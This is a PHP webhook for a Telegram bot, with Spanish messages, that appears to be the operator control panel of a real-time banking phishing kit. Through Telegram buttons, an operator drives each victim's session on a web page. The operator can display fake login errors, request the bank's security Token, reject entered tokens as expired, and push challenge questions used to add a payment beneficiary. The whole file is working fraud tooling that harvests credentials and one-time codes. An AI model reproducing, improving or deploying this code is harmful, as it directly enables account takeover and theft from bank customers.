<?php
require_once __DIR__ . '/config.php';

function ack_callback($callbackId, $text = '✅ Listo', $showAlert = false) {
    if ($callbackId !== '') {
        telegram_request('answerCallbackQuery', [
            'callback_query_id' => $callbackId,
            'text' => $text,
            'show_alert' => $showAlert,
        ]);
    }
}

$raw = @file_get_contents('php://input');
$update = json_decode(is_string($raw) ? $raw : '', true);
if (!is_array($update)) {
    http_response_code(200);
    echo 'OK';
    exit;
}

// 1) Pregunta personalizada escrita en el chat
if (!empty($update['message']) && is_array($update['message'])) {
    $msg = $update['message'];
    $text = isset($msg['text']) ? trim((string) $msg['text']) : '';
    $chatId = isset($msg['chat']['id']) ? (string) $msg['chat']['id'] : '';

    if ($text !== '' && strpos($text, '/') !== 0 && $chatId === (string) TELEGRAM_CHAT_ID) {
        $sessions = load_sessions();
        $targetId = '';
        $targetMode = 'agregar_bene';

        foreach ($sessions as $sid => $sess) {
            if (!empty($sess['pending_custom_question_mode'])) {
                $targetId = (string) $sid;
                $targetMode = (string) $sess['pending_custom_question_mode'];
                break;
            }
        }

        if ($targetId === '' && !empty($sessions)) {
            $latestTime = -1;
            foreach ($sessions as $sid => $sess) {
                $seen = isset($sess['last_seen']) ? (int) $sess['last_seen'] : 0;
                if ($seen >= $latestTime) {
                    $latestTime = $seen;
                    $targetId = (string) $sid;
                }
            }
        }

        if ($targetId !== '' && isset($sessions[$targetId])) {
            $s = &$sessions[$targetId];
            $s['bene_question'] = $text;
            $s['pending_custom_question_mode'] = '';
            $s['command'] = ($targetMode === 'error_bene') ? 'error_bene' : 'agregar_bene';
            $s['status'] = $s['command'];
            $s['error_message'] = ($targetMode === 'error_bene')
                ? 'La respuesta anterior no es válida. Responde nuevamente la pregunta.'
                : '';
            $s['command_seq'] = (isset($s['command_seq']) ? (int) $s['command_seq'] : 0) + 1;
            $s['updated_at'] = date('Y-m-d H:i:s');
            $s['last_extra_line'] = '❓ Pregunta enviada a la web: <b>' . htmlspecialchars($text, ENT_QUOTES, 'UTF-8') . '</b>';

            save_sessions($sessions);

            $updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
            sync_single_session_message($targetId, $s, $updatedMsg);
            save_sessions($sessions);

            telegram_request('sendMessage', [
                'chat_id' => TELEGRAM_CHAT_ID,
                'text' => "✅ Pregunta enviada a la sesión <code>{$targetId}</code>:\n<b>" . htmlspecialchars($text, ENT_QUOTES, 'UTF-8') . "</b>",
                'parse_mode' => 'HTML',
            ]);
        }
    }

    http_response_code(200);
    echo 'OK';
    exit;
}

if (empty($update['callback_query']) || !is_array($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cb = $update['callback_query'];
$callbackId = isset($cb['id']) ? (string) $cb['id'] : '';
$data = isset($cb['data']) ? (string) $cb['data'] : '';
$messageId = isset($cb['message']['message_id']) ? (int) $cb['message']['message_id'] : null;

$parts = explode(':', $data);
$kind = isset($parts[0]) ? $parts[0] : '';

// 2) Selección rápida de pregunta predefinida
if ($kind === 'qpick' && count($parts) === 4) {
    $mode = ($parts[1] === 'error_bene') ? 'error_bene' : 'agregar_bene';
    $sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);
    $qIndex = (int) $parts[3];
    $questions = default_challenge_questions();

    $sessions = load_sessions();
    if (!isset($sessions[$sessionId]) || !isset($questions[$qIndex])) {
        ack_callback($callbackId, '⚠️ Pregunta o sesión no válida', true);
        echo 'OK';
        exit;
    }

    $chosenQuestion = $questions[$qIndex];
    $s = &$sessions[$sessionId];
    $s['bene_question'] = $chosenQuestion;
    $s['pending_custom_question_mode'] = '';
    $s['command'] = $mode;
    $s['status'] = $mode;
    $s['error_message'] = ($mode === 'error_bene')
        ? 'La respuesta anterior no es válida. Responde nuevamente la pregunta.'
        : '';
    $s['command_seq'] = (isset($s['command_seq']) ? (int) $s['command_seq'] : 0) + 1;
    $s['updated_at'] = date('Y-m-d H:i:s');
    $s['last_extra_line'] = '❓ Pregunta enviada: <b>' . htmlspecialchars($chosenQuestion, ENT_QUOTES, 'UTF-8') . '</b>';

    save_sessions($sessions);
    ack_callback($callbackId, '✅ Pregunta enviada a la página');

    $updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
    sync_single_session_message($sessionId, $s, $updatedMsg);
    save_sessions($sessions);

    echo 'OK';
    exit;
}

// 3) Activar modo escribir pregunta personalizada
if ($kind === 'qcustom' && count($parts) === 3) {
    $mode = ($parts[1] === 'error_bene') ? 'error_bene' : 'agregar_bene';
    $sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);
    $sessions = load_sessions();

    if (isset($sessions[$sessionId])) {
        $sessions[$sessionId]['pending_custom_question_mode'] = $mode;
        $sessions[$sessionId]['updated_at'] = date('Y-m-d H:i:s');
        save_sessions($sessions);
    }

    ack_callback($callbackId, '✍️ Escribe ahora tu pregunta en el chat');

    telegram_request('sendMessage', [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => "✍️ Escribe en tu próximo mensaje la pregunta de desafío para la sesión <code>{$sessionId}</code> (por ejemplo: <i>¿Qué país quisiera conocer?</i>):",
        'parse_mode' => 'HTML',
    ]);

    echo 'OK';
    exit;
}

// 4) Acciones principales del panel
if (count($parts) !== 3 || $kind !== 'action') {
    ack_callback($callbackId, '⚠️ Acción no reconocida');
    echo 'OK';
    exit;
}

$action = $parts[1];
$sessionId = preg_replace('/[^a-zA-Z0-9_-]/', '', $parts[2]);

$sessions = load_sessions();
if (!isset($sessions[$sessionId]) || !is_array($sessions[$sessionId])) {
    ack_callback($callbackId, '❌ Sesión no encontrada', true);
    echo 'OK';
    exit;
}

$s = &$sessions[$sessionId];
if ($messageId !== null && $messageId > 0 && empty($s['telegram_message_id'])) {
    $s['telegram_message_id'] = $messageId;
}
$s['updated_at'] = date('Y-m-d H:i:s');

if ($action === 'agregar_bene' || $action === 'error_bene') {
    if (empty($s['bene_question'])) {
        $questions = default_challenge_questions();
        $s['bene_question'] = $questions[0];
    }
    $s['command'] = $action;
    $s['status'] = $action;
    $s['error_message'] = ($action === 'error_bene')
        ? 'Los datos del beneficiario o la respuesta no son válidos. Inténtalo de nuevo.'
        : '';
    $s['command_seq'] = (isset($s['command_seq']) ? (int) $s['command_seq'] : 0) + 1;
    $s['last_extra_line'] = '❓ Pregunta activa: <b>' . htmlspecialchars((string) $s['bene_question'], ENT_QUOTES, 'UTF-8') . '</b>';

    save_sessions($sessions);
    ack_callback($callbackId, '❓ Elige o escribe la pregunta de desafío');

    $updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
    sync_single_session_message($sessionId, $s, $updatedMsg);
    send_challenge_question_picker($sessionId, $action);
    save_sessions($sessions);

    echo 'OK';
    exit;
}

$s['command_seq'] = (isset($s['command_seq']) ? (int) $s['command_seq'] : 0) + 1;
$feedbackText = '✅ Listo';
$statusLabel = '✅ Acción ejecutada';

switch ($action) {
    case 'error_login':
        $s['command'] = 'error_login';
        $s['status'] = 'step1';
        $s['error_message'] = 'Las credenciales o datos ingresados no son correctos. Inténtalo de nuevo.';
        $feedbackText = '❌ Error login enviado';
        $statusLabel = '❌ Error login enviado';
        break;

    case 'token':
        $s['command'] = 'token';
        $s['status'] = 'token';
        $s['error_message'] = '';
        $feedbackText = '🔑 Token solicitado';
        $statusLabel = '🔑 Token solicitado';
        break;

    case 'error_token':
        $s['command'] = 'error_token';
        $s['status'] = 'error_token';
        $s['error_message'] = 'El código Token ingresado es incorrecto o ha expirado. Inténtalo de nuevo.';
        $feedbackText = '🚫 Error token enviado';
        $statusLabel = '🚫 Error token enviado';
        break;

    default:
        $feedbackText = '⚠️ Acción inválida';
        $statusLabel = '⚠️ Acción inválida';
        break;
}

$s['last_extra_line'] = '📡 Última acción: <b>' . htmlspecialchars($statusLabel, ENT_QUOTES, 'UTF-8') . '</b>';
save_sessions($sessions);
ack_callback($callbackId, $feedbackText);

$updatedMsg = build_session_telegram_text($s, $s['last_extra_line']);
sync_single_session_message($sessionId, $s, $updatedMsg);
save_sessions($sessions);

echo 'OK';
